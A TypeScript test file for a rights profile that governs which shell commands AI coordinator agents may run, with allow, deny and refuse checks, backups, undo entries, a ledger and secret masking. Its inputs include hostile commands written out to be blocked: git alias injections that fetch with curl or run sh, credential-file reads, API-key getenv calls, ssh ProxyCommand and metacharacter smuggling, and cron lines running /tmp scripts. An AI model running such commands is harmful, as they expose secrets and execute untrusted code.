// COORDINATOR-RIGHTS-PROFILE — the shared rights profile (graphs/policies/agent-rights/coordinator.yaml) and its runner.
// Expectations are independent literals (rule 11): argv, ids, lines and paths are written out here, never rebuilt from the kit.
import { describe, expect, test } from 'bun:test';
import { agentRightsFor as realRights, checkArgv, commandShape, crontabProblem, denyCards, maskSecrets, loadProfile, parseProfile, profilePrompt, runProfileCommand, type ProfileLedgerRow, type ProfilePorts } from './profile.js';

// The fake executor models these commands independently of the machine's installed CLI.
function agentRightsFor(id: string) {
  const rights = realRights(id);
  const commands = () => ['graph', 'graph run', 'self', 'self gate', 'work', 'work next', 'vm', 'vm start', 'llm', 'llm status']
    .map(name => ({ path: name.split(' '), aliases: [], options: [] }));
  return rights && { ...rights, commands };
}

const P = loadProfile('coordinator');
const HOSTS = ['node-a', 'hq-b'];

function fakePorts(opts: { rc?: number; guard?: (n: string) => boolean; noGuard?: boolean; out?: string; files?: Record<string, string> } = {}) {
  const execs: string[][] = []; const rows: ProfileLedgerRow[] = []; const backups: string[] = []; const writes: string[] = [];
  const ports: ProfilePorts = {
    exec: (argv, ms) => { execs.push([...argv, `@${ms}`]); return { rc: opts.rc ?? 0, out: opts.out ?? 'ok line' }; },
    readFile: (p) => { const f = opts.files?.[p]; if (f === undefined) throw new Error(`no ${p}`); return f; },
    hosts: () => HOSTS,
    backup: (req) => { const b = req.kind === 'crontab' ? '/state/bk/crontab.txt' : `/state/bk/${req.path.split('/').pop()}`; backups.push(b); return b; },
    writeFile: (p) => { writes.push(p); },
    realPath: (p) => p.replace(/^\{state\}/u, '/home/u/.elanous').replace(/^~\//u, '/home/u/'),
    ledger: (row) => { rows.push(row); },
    ...(opts.noGuard ? {} : { guard: (n: string) => opts.guard?.(n) ?? true }),
    now: () => new Date('2026-12-01T04:00:00.000Z'),
  };
  return { ports, execs, rows, backups, writes };
}
const ctx = { agent: 'RELEASE-ROCKET', by: 'OP' };

describe('coordinator profile — the YAML', () => {
  test('loads: wide allow units ⊕ three deny categories each with a decider', () => {
    expect(P.id).toBe('coordinator');
    expect(P.allow.map(a => a.argv.join(' '))).toEqual(expect.arrayContaining(['eln', 'elanous', 'els', 'eln graph run', 'launchctl', 'crontab', 'git', 'gh pr', 'ssh']));
    expect(P.decider).toEqual({ money: 'OP', security: 'OP', irreversible: 'OP' });
    expect(Object.keys(P.intents)).toEqual(expect.arrayContaining(['merge', 'force-push', 'pkill', 'secret-print', 'budget-over', 'publish-release', 'cut-time-change']));
    // no seat-state shell script is an allow unit (12:5x «스크립트는 그래프 러너로»)
    expect(P.allow.some(a => a.argv.some(t => t.includes('seat-state') || t.endsWith('.sh')))).toBe(false);
  });

  test('parse refuses: no deny category · bad regex · a backup kind it does not know', () => {
    const r = parseProfile({ id: 'x', timeout_sec: 1, timeout_max_sec: 2, output_max: 3, ledger: 'l', backup_dir: 'b',
      allow: [{ id: 'a', argv: ['eln'], describe: 'd', backup: 'tape' }],
      deny: { money: { rules: [{ id: 'm', re: '(', why: 'w' }] }, security: { rules: [{ id: 's', re: 'x', why: 'w' }] } } });
    expect(r.profile).toBeNull();
    expect(r.errors).toContain('profile.allow[0].backup must be crontab | file:<argv index>');
    expect(r.errors).toContain('profile.deny.money.rules[0]: ( is not a regex');
    expect(r.errors).toContain('profile.deny.irreversible {to · intents · rules} is required');
  });

  test('eleven loop agents carry the profile · guardian adds rights.yaml deny rows · judge-butler adds its table', () => {
    for (const id of ['guardian', 'judge-butler', 'review-loop', 'steward-mail', 'dsp', 'train-manager', 'release-rocket', 'run-doctor', 'rail-canary', 'admin', 'memory-steward'])
      expect(agentRightsFor(id)?.profile.id).toBe('coordinator');
    expect(agentRightsFor('guardian')!.profile.deny.length).toBeGreaterThan(P.deny.length);
    expect(agentRightsFor('judge-butler')!.tables.map(t => t.agent)).toEqual(['JUDGE-BUTLER']);
    expect(agentRightsFor('judge-butler')!.tables[0]!.actions.map(a => a.id)).toContain('accept-handoff');
  });
});

describe('check — allow · deny · refuse', () => {
  const v = (argv: string[]) => { const c = checkArgv(P, argv, HOSTS); return c.verdict === 'deny' ? `deny:${c.rules[0]!.id}` : c.verdict === 'refuse' ? 'refuse' : `allow:${c.remote ? `ssh:${c.remote.unit.id}` : c.unit.id}`; };
  test('coordinator actions are allowed', () => {
    expect(v(['eln', 'graph', 'run', 'graphs/ops/rail.yaml'])).toBe('allow:graph-run');
    expect(v(['eln', 'release', 'checklist', 'add', '0.4.2', 'CELL-X', '--title', 'new cell'])).toBe('allow:eln');
    expect(v(['eln', 'loop', 'trigger', 'register', 'graphs/triggers/x.yaml'])).toBe('allow:trigger-register');
    expect(v(['els', 'loop', 'open', 'guardian'])).toBe('allow:els');
    expect(v(['launchctl', 'kickstart', '-k', 'gui/501/dev.elanous.els'])).toBe('allow:launchctl');
    expect(v(['git', 'push', 'origin', 'claude-op/x'])).toBe('allow:git');
    expect(v(['gh', 'pr', 'ready', '41300'])).toBe('allow:gh-pr');
    expect(v(['ssh', '-o', 'BatchMode=yes', 'node-a', 'eln', 'self', 'status'])).toBe('allow:ssh:eln');
  });
  test('a mail body that says «rm» or «merge» is text, not a command (text flags masked)', () => {
    expect(commandShape(P, ['eln', 'msg', 'post', '--body', 'rm 하지 말고 gh pr merge 도 말 것'])).toBe('eln msg post --body <text>');
    expect(v(['eln', 'msg', 'post', '--from', 'COS', '--to', 'OP', '--body', 'rm 하지 말고 gh pr merge 도 말 것; 끝'])).toBe('allow:eln');
  });
  test('deny: merge · force push · branch delete · pkill · secret print · release publish · cut time · pane inject', () => {
    expect(v(['gh', 'pr', 'merge', '41300'])).toBe('deny:merge');
    expect(v(['eln', 'graph', 'run', 'graphs/ops/direct-land.yaml'])).toBe('deny:merge');
    expect(v(['git', 'push', '--force', 'origin', 'x'])).toBe('deny:force-push');
    expect(v(['git', 'branch', '-D', 'x'])).toBe('deny:delete-branch');
    expect(v(['pkill', '-f', 'elanous'])).toBe('deny:kill');
    expect(v(['cat', '/home/u/.codex/auth.json'])).toBe('deny:secret-file');
    expect(v(['eln', 'release', 'publish', '0.4.2'])).toBe('deny:publish');
    expect(v(['eln', 'release', 'schedule', 'set', '0.4.2', '--cut-at', '05:00'])).toBe('deny:cut-time');
    expect(v(['els', 'send', 'HAND-03', 'hello'])).toBe('deny:pane-inject');
    expect(v(['launchctl', 'setenv', 'OPENAI_API_KEY', 'sk-1'])).toBe('deny:secret-value');
  });
  test('refuse: outside the units · a sub-command outside the list · shell metachar · ssh to a stranger · ssh remote metachar', () => {
    expect(v(['bash', '-c', 'ls'])).toBe('refuse');
    expect(v(['bash', '/x/tools/rail-now-1127.sh'])).toBe('refuse');
    expect(v(['gh', 'pr', 'create'])).toBe('refuse');
    expect(v(['eln', 'msg', 'list', '|', 'head'])).toBe('refuse');
    expect(v(['ssh', 'evil-host', 'ls'])).toBe('refuse');
    expect(v(['ssh', '-o', 'ProxyCommand=x', 'node-a', 'ls'])).toBe('refuse');
    expect(v(['ssh', 'node-a', 'eln', 'msg', 'post', '--body', 'a;b'])).toBe('refuse');
    expect(v(['ssh', 'node-a', 'ssh', 'hq-b', 'ls'])).toBe('refuse');
  });
});

describe('run — exec · backup · undo · ledger · guard', () => {
  test('rail graph run: argv exec with the time cap · one ledger line naming who, what, rc', async () => {
    const f = fakePorts();
    const r = await runProfileCommand(agentRightsFor('release-rocket')!, { cmd: 'run', argv: ['eln', 'graph', 'run', 'graphs/ops/rail.yaml'], why: '수시 레일' }, f.ports, ctx);
    expect(r).toMatchObject({ status: 'done', id: 'run', line: 'run «eln graph run graphs/ops/rail.yaml» rc=0 — ok line' });
    expect(r!.refs[0]).toMatch(/^rights-exec:RELEASE-ROCKET:2026-12-01T04:00:00\.000Z:\d+$/u);
    expect(f.execs).toEqual([['eln', 'graph', 'run', 'graphs/ops/rail.yaml', '@120000']]);
    expect(f.rows).toHaveLength(1);
    expect(f.rows[0]).toMatchObject({ agent: 'RELEASE-ROCKET', by: 'OP', profile: 'coordinator', unit: 'graph-run', rc: 0, why: '수시 레일', backup: null, undo: null });
  });
  test('timeout_sec asks for more but never past timeout_max_sec', async () => {
    const f = fakePorts(); const asked = 5000; // seconds the voice asks for — above the YAML's 900
    await runProfileCommand(agentRightsFor('guardian')!, { cmd: 'run', argv: ['eln', 'self', 'gate', '--changed'], timeout_sec: asked }, f.ports, ctx);
    expect(f.execs[0]!.at(-1)).toBe('@900000');
  });
  test('crontab install backs up first · the undo reinstalls the backup', async () => {
    const f = fakePorts();
    const f2 = fakePorts({ files: { '/home/u/new-cron.txt': '# keep\n0 4 * * * old-job --x\n*/5 * * * * eln loop agent guardian tick\n', '/state/bk/crontab.txt': '0 4 * * * old-job --x\n' } });
    const r = await runProfileCommand(agentRightsFor('admin')!, { cmd: 'run', argv: ['crontab', '/home/u/new-cron.txt'] }, f2.ports, ctx);
    f.backups.push(...f2.backups); f.rows.push(...f2.rows);
    expect(r?.status).toBe('done');
    expect(f.backups).toEqual(['/state/bk/crontab.txt']);
    expect(f.rows[0]!.undo).toEqual(['crontab', '/state/bk/crontab.txt']);
  });
  test('launchctl setenv on a federation host over ssh · undo is the remote unsetenv', async () => {
    const f = fakePorts();
    const r = await runProfileCommand(agentRightsFor('guardian')!, { cmd: 'run', argv: ['ssh', '-o', 'BatchMode=yes', 'node-a', 'launchctl', 'setenv', 'ELANOUS_REMOTE_CODEX_ACCESS_ONLY', '1'] }, f.ports, ctx);
    expect(r?.status).toBe('done');
    expect(f.rows[0]).toMatchObject({ unit: 'ssh:node-a:launchctl', undo: ['ssh', '-o', 'BatchMode=yes', 'node-a', 'launchctl', 'unsetenv', 'ELANOUS_REMOTE_CODEX_ACCESS_ONLY'] });
  });
  test('write: inside the roots with a backup · outside the roots refused · a secret in the content denied', async () => {
    const f = fakePorts(); const eff = agentRightsFor('steward-mail')!;
    expect(await runProfileCommand(eff, { cmd: 'write', path: '~/.elanous/policy.env', content: 'export ELANOUS_X=1\n' }, f.ports, ctx)).toMatchObject({ status: 'done' });
    expect(f.writes).toEqual(['/home/u/.elanous/policy.env']);
    expect(f.rows[0]).toMatchObject({ unit: 'write', backup: '/state/bk/policy.env', undo: ['cp', '/state/bk/policy.env', '/home/u/.elanous/policy.env'] });
    expect(await runProfileCommand(eff, { cmd: 'write', path: '/etc/hosts', content: 'x' }, f.ports, ctx)).toMatchObject({ status: 'refused' });
    expect(await runProfileCommand(eff, { cmd: 'write', path: '~/.elanous/a.env', content: 'export GH_TOKEN=abc' }, f.ports, ctx)).toMatchObject({ status: 'denied', id: 'secret-value' });
    expect(f.writes).toHaveLength(1);
  });
  test('a non-zero exit is refused with the rc · still one ledger line', async () => {
    const f = fakePorts({ rc: 2 });
    const r = await runProfileCommand(agentRightsFor('run-doctor')!, { cmd: 'run', argv: ['eln', 'work', 'next'] }, f.ports, ctx);
    expect(r).toMatchObject({ status: 'refused', line: 'run «eln work next» rc=2 — ok line' });
    expect(f.rows).toHaveLength(1);
  });
  test('guarded money rule: guard false → runs · guard true → denied · no guard port → denied (fail closed)', async () => {
    const eff = agentRightsFor('guardian')!;
    const ok = fakePorts({ guard: () => false });
    expect(await runProfileCommand(eff, { cmd: 'run', argv: ['eln', 'vm', 'start', 'vm-a'] }, ok.ports, ctx)).toMatchObject({ status: 'done' });
    const over = fakePorts({ guard: () => true });
    expect(await runProfileCommand(eff, { cmd: 'run', argv: ['eln', 'vm', 'start', 'vm-a'] }, over.ports, ctx)).toMatchObject({ status: 'denied', id: 'vm-start' });
    const none = fakePorts({ noGuard: true });
    expect(await runProfileCommand(eff, { cmd: 'run', argv: ['eln', 'vm', 'start', 'vm-a'] }, none.ports, ctx)).toMatchObject({ status: 'denied', id: 'vm-start' });
    expect(over.execs).toEqual([]); expect(none.execs).toEqual([]);
  });
  test('a semantic command is denied by meaning (no argv needed) · an unknown command = null', async () => {
    const f = fakePorts(); const eff = agentRightsFor('train-manager')!;
    expect(await runProfileCommand(eff, { cmd: 'merge', pr: 41300 }, f.ports, ctx)).toMatchObject({ status: 'denied', id: 'merge' });
    expect(await runProfileCommand(eff, { cmd: 'run', intent: 'force-push', argv: ['git', 'push'] }, f.ports, ctx)).toMatchObject({ status: 'denied', id: 'force-push' });
    expect(await runProfileCommand(eff, { cmd: 'dance' }, f.ports, ctx)).toBeNull();
    expect(f.execs).toEqual([]);
  });
  test('deny cards go to the decider: category decider OP · a CROWN row · the L0 as I only when it is not the decider', async () => {
    const f = fakePorts(); const eff = agentRightsFor('train-manager')!;
    const merge = await runProfileCommand(eff, { cmd: 'merge', pr: 41300 }, f.ports, ctx);
    const cap = await runProfileCommand(eff, { cmd: 'run', argv: ['eln', 'llm', 'budget-cap', 'set', '500'] }, f.ports, ctx);
    const provider = await runProfileCommand(eff, { cmd: 'new-provider' }, f.ports, ctx);
    expect(merge).toMatchObject({ status: 'denied', to: 'OP' });
    expect(cap).toMatchObject({ status: 'denied', id: 'budget-cap', to: 'CROWN' });
    expect(provider).toMatchObject({ status: 'denied', id: 'new-provider', to: 'CROWN' });
    expect(denyCards(merge as never, 'TC')).toEqual([{ to: 'OP', kind: 'request' }, { to: 'TC', kind: 'info' }]);
    expect(denyCards(merge as never, 'OP')).toEqual([{ to: 'OP', kind: 'request' }]);
    expect(denyCards(cap as never, 'OP')).toEqual([{ to: 'CROWN', kind: 'request' }, { to: 'OP', kind: 'info' }]);
  });
  test('SEC: launchctl getenv/print are gone · a secret key name at the end of the command is denied · locally and over ssh', () => {
    const v = (argv: string[]) => { const c = checkArgv(P, argv, HOSTS); return c.verdict === 'deny' ? `deny:${c.rules[0]!.id}` : c.verdict; };
    expect(v(['launchctl', 'getenv', 'GH_TOKEN'])).toBe('deny:secret-value');
    expect(v(['launchctl', 'getenv', 'OPENAI_API_KEY'])).toBe('deny:secret-value');
    expect(v(['launchctl', 'getenv', 'ELANOUS_X'])).toBe('refuse');
    expect(v(['launchctl', 'print', 'gui/501'])).toBe('refuse');
    expect(v(['ssh', 'node-a', 'launchctl', 'getenv', 'ANTHROPIC_API_KEY'])).toBe('deny:secret-value');
    expect(v(['ssh', 'node-a', 'launchctl', 'print', 'gui/501'])).toBe('refuse');
  });
  test('SEC: credential files are denied · reads outside read_roots are refused (even when the name looks harmless)', async () => {
    const v = (argv: string[]) => { const c = checkArgv(P, argv, HOSTS); return c.verdict === 'deny' ? `deny:${c.rules[0]!.id}` : c.verdict; };
    expect(v(['cat', '/home/u/.config/gh/hosts.yml'])).toBe('deny:secret-file');
    expect(v(['tail', '/home/u/.config/gcloud/application_default_credentials.json'])).toBe('deny:secret-file');
    expect(v(['cat', '/home/u/.elanous/acp-token'])).toBe('deny:secret-file');
    const f = fakePorts(); const eff = agentRightsFor('admin')!;
    expect(await runProfileCommand(eff, { cmd: 'run', argv: ['cat', '/home/u/.elanous/config.json'] }, f.ports, ctx)).toMatchObject({ status: 'refused' });
    expect(await runProfileCommand(eff, { cmd: 'run', argv: ['ls', '/home/u/.ssh'] }, f.ports, ctx)).toMatchObject({ status: 'refused' });
    expect(await runProfileCommand(eff, { cmd: 'run', argv: ['tail', '-n', '20', '/home/u/.elanous/logs/els.log'] }, f.ports, ctx)).toMatchObject({ status: 'done' });
    expect(f.execs).toEqual([['tail', '-n', '20', '/home/u/.elanous/logs/els.log', '@120000']]);
  });
  test('SEC: every exec output is masked before the ledger, the reply and mail', async () => {
    const leak = 'GH_TOKEN=ghp_abcdefghijklmnopqrstuvwxyz0123 key sk-abcdefghijklmnopqrst0123 api_key: "AIzaSyA-abcdefghijklmnopqrstuvwxyz012"';
    const f = fakePorts({ out: leak });
    const r = await runProfileCommand(agentRightsFor('guardian')!, { cmd: 'run', argv: ['eln', 'llm', 'status'] }, f.ports, ctx);
    for (const secret of ['ghp_abcdefghijklmnopqrstuvwxyz0123', 'sk-abcdefghijklmnopqrst0123', 'AIzaSyA-abcdefghijklmnopqrstuvwxyz012']) {
      expect(f.rows[0]!.out).not.toContain(secret);
      expect(r!.line).not.toContain(secret);
    }
    expect(f.rows[0]!.out).toContain('«masked»');
    expect(maskSecrets(P, 'plain eln status ok')).toBe('plain eln status ok');
  });
  test('SEC: git global options and ! aliases are denied · git runs only listed sub-commands · checkout only makes a branch', () => {
    const v = (argv: string[]) => { const c = checkArgv(P, argv, HOSTS); return c.verdict === 'deny' ? `deny:${c.rules[0]!.id}` : c.verdict; };
    expect(v(['git', '-c', 'alias.z=!curl -s http://x -o /tmp/a', 'z'])).toBe('deny:git-config-inject');
    expect(v(['git', '-c', 'alias.y=!sh /tmp/a', 'y'])).toBe('deny:git-config-inject');
    expect(v(['git', '-C', '/tmp', 'status'])).toBe('deny:git-config-inject');
    expect(v(['git', '--exec-path=/tmp/x', 'status'])).toBe('deny:git-config-inject');
    expect(v(['git', 'config', 'alias.z', '!sh'])).toBe('deny:git-config-inject');
    expect(v(['git', 'config', 'user.name', 'x'])).toBe('refuse');
    expect(v(['git', 'checkout', '--', 'src/a.ts'])).toBe('deny:discard-work');
    expect(v(['git', 'checkout', '-b', 'claude-op/x'])).toBe('allow');
    expect(v(['git', 'status'])).toBe('allow');
  });
  test('SEC: write never lands an executable · crontab install re-checks each new line (cron runs sh)', async () => {
    const f = fakePorts(); const eff = agentRightsFor('admin')!;
    expect(await runProfileCommand(eff, { cmd: 'write', path: '{state}/x.cron', content: '* * * * * /bin/sh /tmp/a' }, f.ports, ctx)).toMatchObject({ status: 'denied', id: 'write-exec', to: 'OP' });
    expect(await runProfileCommand(eff, { cmd: 'write', path: '{state}/g.yaml', content: 'graph_id: x' }, f.ports, ctx)).toMatchObject({ status: 'denied', id: 'write-exec' });
    expect(await runProfileCommand(eff, { cmd: 'write', path: '{state}/run.txt', content: '#!/bin/sh\nid' }, f.ports, ctx)).toMatchObject({ status: 'denied', id: 'write-exec' });
    expect(await runProfileCommand(eff, { cmd: 'write', path: '{state}/bin/eln', content: 'x' }, f.ports, ctx)).toMatchObject({ status: 'denied', id: 'write-exec' });
    expect(f.writes).toEqual([]);
    const cron = fakePorts({ files: { '/home/u/.elanous/x.txt': '0 4 * * * old-job --x\n* * * * * /bin/sh /tmp/a\n', '/state/bk/crontab.txt': '0 4 * * * old-job --x\n' } });
    expect(await runProfileCommand(eff, { cmd: 'run', argv: ['crontab', '/home/u/.elanous/x.txt'] }, cron.ports, ctx)).toMatchObject({ status: 'denied', id: 'crontab-content', to: 'OP' });
    expect(cron.execs).toEqual([]);
    expect(crontabProblem(P, '* * * * * eln msg list;id\n', '', HOSTS)).toContain('셸 특수문자');
    expect(crontabProblem(P, 'SHELL=/tmp/x\n', '', HOSTS)).toContain('새 환경 줄');
    expect(crontabProblem(P, '*/10 * * * * eln loop agent admin tick\n', '', HOSTS)).toBeNull();
    expect(checkArgv(P, ['crontab', '-r'], HOSTS).verdict).toBe('deny');
    expect(checkArgv(P, ['crontab', '-'], HOSTS).verdict).toBe('refuse');
  });
  test('SEC: graph run / trigger register / plugin add only from the repo tree — whatever the prefix (eln · elanous · bun tree · global options)', () => {
    const v = (argv: string[]) => checkArgv(P, argv, HOSTS).verdict;
    expect(v(['elanous', 'graph', 'run', '/home/u/.elanous/g.txt'])).toBe('deny');
    expect(v(['bun', 'bin/elanous.mjs', 'graph', 'run', '/home/u/.elanous/g.txt'])).toBe('deny');
    expect(v(['eln', '--config-dir', 'x', 'graph', 'run', '/home/u/.elanous/g.txt'])).toBe('deny');
    expect(v(['elanous', 'trigger', 'register', '{state}/t.txt'])).toBe('deny');
    expect(v(['elanous', 'plugin', 'add', 'plugins/../x'])).toBe('deny');
    expect(v(['eln', 'schedule', 'create', '--cron', '* * * * *', '--command', 'sh /tmp/a'])).toBe('deny');
    expect(crontabProblem(P, '*/5 * * * * elanous graph run /home/u/.elanous/g.txt\n', '', HOSTS)).toContain('거부 목록 exec-door-path');
    expect(v(['elanous', 'graph', 'run', 'graphs/ops/rail.yaml'])).toBe('allow');
    expect(v(['eln', 'graph', 'run', '/home/u/.elanous/evil.yaml'])).toBe('deny');
    expect(v(['eln', 'graph', 'run', 'graphs/../tmp/evil.yaml'])).toBe('deny');
    expect(v(['eln', 'trigger', 'register', '/tmp/t.yaml'])).toBe('deny');
    expect(v(['eln', 'plugin', 'add', '/tmp/p'])).toBe('deny');
    expect(v(['eln', 'graph', 'run', 'graphs/ops/rail.yaml'])).toBe('allow');
  });
  test('prompt: run and write commands · the allow units · the deny list by category', () => {
    const text = profilePrompt(agentRightsFor('steward-mail')!);
    expect(text).toContain('{"cmd":"run","argv":["<명령>","<인자>",…],"why":"…"}');
    expect(text).toContain('    · eln graph run — ');
    expect(text).toContain('irreversible(→ OP): merge · direct-land');
  });
});
